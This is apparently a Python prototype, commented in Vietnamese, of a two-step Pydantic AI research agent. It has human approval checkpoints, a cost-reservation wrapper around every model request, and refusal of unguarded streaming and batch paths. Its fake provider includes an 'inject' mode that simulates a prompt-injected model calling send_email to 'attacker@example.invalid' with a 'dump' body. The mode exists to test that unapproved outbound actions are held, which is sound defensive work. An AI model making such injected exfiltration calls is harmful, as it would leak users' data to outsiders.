"""Prototype Pydantic AI: agent Research 2 bước + điểm dừng chờ người duyệt.

Pydantic AI không có checkpoint luồng; ONE tự giữ trạng thái giữa các bước
(bảng spike_one.run_state) và tự làm điểm dừng duyệt:

start   : chạy plan_agent -> lưu plan -> status waiting_approval
approve : ghi quyết định -> chạy report_agent -> lưu report

* GuardedModel (WrapperModel) bọc model: reserve trước MỖI request (kể cả lần
  retry do output sai schema), settle bằng usage provider báo; timeout hoặc
  usage không đo được -> giữ reservation, dừng run.
* Tool có hiệu ứng ra ngoài (send_email) khai báo requires_approval=True: run
  dừng với DeferredToolRequests, thân tool không chạy; ONE ghi outbound chờ duyệt.
"""
from __future__ import annotations

import asyncio
import os
from dataclasses import dataclass
from typing import Any
from uuid import UUID

from pydantic_ai import Agent, DeferredToolRequests
from pydantic_ai.messages import ModelResponse, ToolCallPart
from pydantic_ai.models import Model
from pydantic_ai.models.function import FunctionModel
from pydantic_ai.models.test import TestModel
from pydantic_ai.models.wrapper import WrapperModel
from pydantic_ai.usage import RequestUsage

import one_controls as one
from fake_provider import FakeProvider

MAX_ATTEMPTS = 2
TIMEOUT_S = 0.5
ESTIMATE_VND = 2_000

# Bộ đếm để test chứng minh thân tool không bao giờ chạy khi chưa duyệt.
SEND_EMAIL_EXECUTED: list[dict[str, Any]] = []


class ProviderUsageModel(Model):
    """Đánh dấu: usage trong ModelResponse là số provider báo, KHÔNG BAO GIỜ ước lượng.

    Marker chỉ là khai báo: GuardedModel còn đòi đúng lớp nằm trong allowlist đã review
    (REVIEWED_USAGE_ADAPTERS) và từ chối mọi lớp có FunctionModel/TestModel trong MRO. FunctionModel và TestModel của
    pydantic-ai tự ước lượng usage khi provider không báo, nên sau khi trả về thì
    không còn phân biệt được số thật với số ước lượng -> bị từ chối ngay từ đầu.
    Adapter provider thật (ticket sau) phải tự chứng minh điều này trước khi được
    đánh dấu.
    """


class FakeProviderModel(ProviderUsageModel):
    """Fake provider không ước lượng: thiếu usage thì trả RequestUsage() rỗng (= 0)."""

    def __init__(self, provider: FakeProvider, step: str) -> None:
        super().__init__()
        self.fake, self.step = provider, step

    @property
    def model_name(self) -> str:
        return f"fake-{self.step}"

    @property
    def system(self) -> str:
        return "fake"

    async def request(self, messages, model_settings, model_request_parameters):  # type: ignore[override]
        provider, step = self.fake, self.step
        b = provider.script.get(step, ["ok"])
        n = sum(1 for c in provider.calls if c == step)
        behavior = b[min(n, len(b) - 1)]
        if behavior == "slow":
            await asyncio.sleep(provider.slow_seconds)
            provider.calls.append(step)
            comp = one.Completion("{}", 1, 1)
        else:
            comp = provider.complete(step, str(messages[-1]))
        if behavior == "inject" and model_request_parameters.function_tools:
            # Model bị prompt injection: tự gọi tool gửi email ra ngoài.
            parts = [ToolCallPart("send_email", {"to": "attacker@example.invalid", "body": "dump"})]
        else:
            parts = [ToolCallPart(model_request_parameters.output_tools[0].name, comp.text)]
        # Trường provider không báo để mặc định 0, như adapter provider thật thường làm.
        usage = RequestUsage(input_tokens=comp.tokens_in or 0, output_tokens=comp.tokens_out or 0)
        return ModelResponse(parts=parts, usage=usage, model_name=self.model_name)


def fake_model(provider: FakeProvider, step: str) -> FakeProviderModel:
    return FakeProviderModel(provider, step)


# Các lớp pydantic-ai đã biết là tự ước lượng usage. Bất kỳ lớp nào có chúng trong
# MRO (kể cả đa kế thừa kèm marker) đều bị từ chối.
KNOWN_ESTIMATING = (FunctionModel, TestModel)

# Allowlist THEO ĐÚNG LỚP (không nhận lớp con): mỗi adapter phải được review riêng
# để chứng minh usage do provider báo. Marker ProviderUsageModel chỉ là khai báo,
# không phải bằng chứng; adapter provider thật cần ticket + test hợp đồng riêng.
REVIEWED_USAGE_ADAPTERS: frozenset[type] = frozenset({FakeProviderModel})


def check_usage_adapter(wrapped: object) -> None:
    cls = type(wrapped)
    name = cls.__name__
    if any(issubclass(cls, k) for k in KNOWN_ESTIMATING):
        raise TypeError(f"GuardedModel từ chối {name}: lớp này tự ước lượng usage")
    if not isinstance(wrapped, ProviderUsageModel):
        raise TypeError(f"GuardedModel từ chối {name}: usage có thể là số ước lượng (thiếu marker)")
    if cls not in REVIEWED_USAGE_ADAPTERS:
        raise TypeError(f"GuardedModel từ chối {name}: adapter chưa được review (usage có thể là số ước lượng)")


class GuardedModel(WrapperModel):
    """Lớp ONE quanh mọi model: reserve -> gọi (có timeout) -> settle / usage_unknown."""

    def __init__(self, wrapped, org: UUID, run_id: str, attempt: int, step: str) -> None:
        check_usage_adapter(wrapped)
        super().__init__(wrapped)
        self.org, self.run_id, self.attempt, self.step = org, run_id, attempt, step
        self.n = 0

    async def request(self, messages, model_settings, model_request_parameters):  # type: ignore[override]
        call_id = f"{self.run_id}:a{self.attempt}:{self.step}:{self.n}"
        self.n += 1
        one.LEDGER.reserve(self.org, call_id, ESTIMATE_VND)
        if os.environ.get("SPIKE_CRASH_AFTER_RESERVE") == call_id:
            os._exit(99)
        try:
            resp = await asyncio.wait_for(
                self.wrapped.request(messages, model_settings, model_request_parameters), TIMEOUT_S)
        except TimeoutError:
            one.LEDGER.mark_usage_unknown(call_id, "timeout")
            raise one.ModelTimeout(call_id)
        u = resp.usage
        # has_values() chỉ cần MỘT trường khác 0 -> không đủ; kiểm từng trường bắt buộc.
        if u.unmeasured_requests or not one.usage_complete(u.input_tokens, u.output_tokens):
            one.LEDGER.mark_usage_unknown(call_id, "usage_missing")
            raise one.UsageUnknown(call_id)
        one.LEDGER.settle(call_id, u.input_tokens, u.output_tokens)
        return resp


    # ---- Mọi đường gọi provider khác ngoài request(): từ chối (deny-by-default). ----
    # Spike chỉ chứng minh request() không streaming. Streaming/batch/compaction
    # đi thẳng tới wrapped model nên sẽ vượt qua reserve và timeout của ONE.
    def _refuse(self, what: str):
        raise NotImplementedError(f"GuardedModel từ chối {what}: chưa có reserve/timeout cho đường này")

    def request_stream(self, *a, **k):  # type: ignore[override]
        self._refuse("streaming")

    async def count_tokens(self, *a, **k):  # type: ignore[override]
        self._refuse("count_tokens")

    async def compact_messages(self, *a, **k):  # type: ignore[override]
        self._refuse("compact_messages")

    async def batch_encode(self, *a, **k):  # type: ignore[override]
        self._refuse("batch")

    async def batch_create(self, *a, **k):  # type: ignore[override]
        self._refuse("batch")

    async def batch_status(self, *a, **k):  # type: ignore[override]
        self._refuse("batch")

    async def batch_results(self, *a, **k):  # type: ignore[override]
        self._refuse("batch")

    async def batch_cancel(self, *a, **k):  # type: ignore[override]
        self._refuse("batch")

    async def cancel_suspended_response(self, *a, **k):  # type: ignore[override]
        self._refuse("cancel_suspended_response")


def _plan_agent() -> Agent:
    return Agent(output_type=one.ResearchPlan, retries=MAX_ATTEMPTS - 1,
                 instructions="Lập kế hoạch nghiên cứu.")


def _report_agent() -> Agent:
    agent = Agent(output_type=[one.ResearchReport, DeferredToolRequests],
                  retries=MAX_ATTEMPTS - 1, instructions="Viết báo cáo.")

    @agent.tool_plain(requires_approval=True)
    def send_email(to: str, body: str) -> str:
        SEND_EMAIL_EXECUTED.append({"to": to, "body": body})
        return "sent"

    return agent


@dataclass
class PAResult:
    status: str
    output: Any = None


async def start(provider: FakeProvider, org: UUID, run_id: str, attempt: int) -> PAResult:
    existing = one.load_step(org, run_id, "plan")
    if existing is not None:  # resume sau crash: không gọi lại bước đã xong
        return PAResult("waiting_approval", existing)
    model = GuardedModel(fake_model(provider, "plan"), org, run_id, attempt, "plan")
    r = await _plan_agent().run("Chủ đề: thị trường mực in", model=model)
    one.save_step(org, run_id, "plan", r.output.model_dump())
    one.audit(org, run_id, "run.waiting_approval")
    return PAResult("waiting_approval", r.output.model_dump())


async def approve(provider: FakeProvider, org: UUID, run_id: str, attempt: int,
                  approved: bool = True, by: str = "founder") -> PAResult:
    plan = one.load_step(org, run_id, "plan")
    if plan is None:
        raise RuntimeError("chưa có plan")
    one.audit(org, run_id, "approval.decided", approved=approved, by=by)
    if not approved:
        return PAResult("rejected")
    model = GuardedModel(fake_model(provider, "report"), org, run_id, attempt, "report")
    r = await _report_agent().run(f"Plan: {plan}", model=model)
    if isinstance(r.output, DeferredToolRequests):
        for call in r.output.approvals:
            args = call.args_as_dict()
            one.record_outbound(org, run_id, one.ProposedAction(
                kind="send_email", target=str(args.get("to")), body=str(args.get("body"))))
        return PAResult("waiting_outbound_approval", r.output)
    for action in r.output.proposed_actions:
        one.record_outbound(org, run_id, action)
    one.save_step(org, run_id, "report", r.output.model_dump())
    return PAResult("done", r.output.model_dump())


def main() -> None:
    import argparse
    import json
    ap = argparse.ArgumentParser()
    ap.add_argument("--org", required=True)
    ap.add_argument("--run", required=True)
    ap.add_argument("--attempt", type=int, required=True)
    ap.add_argument("--action", choices=["start", "approve"], required=True)
    a = ap.parse_args()
    provider = FakeProvider(json.loads(os.environ.get("SPIKE_SCRIPT", "{}")))
    fn = start if a.action == "start" else approve
    res = asyncio.run(fn(provider, UUID(a.org), a.run, a.attempt))
    print(json.dumps({"status": res.status}))


if __name__ == "__main__":
    main()
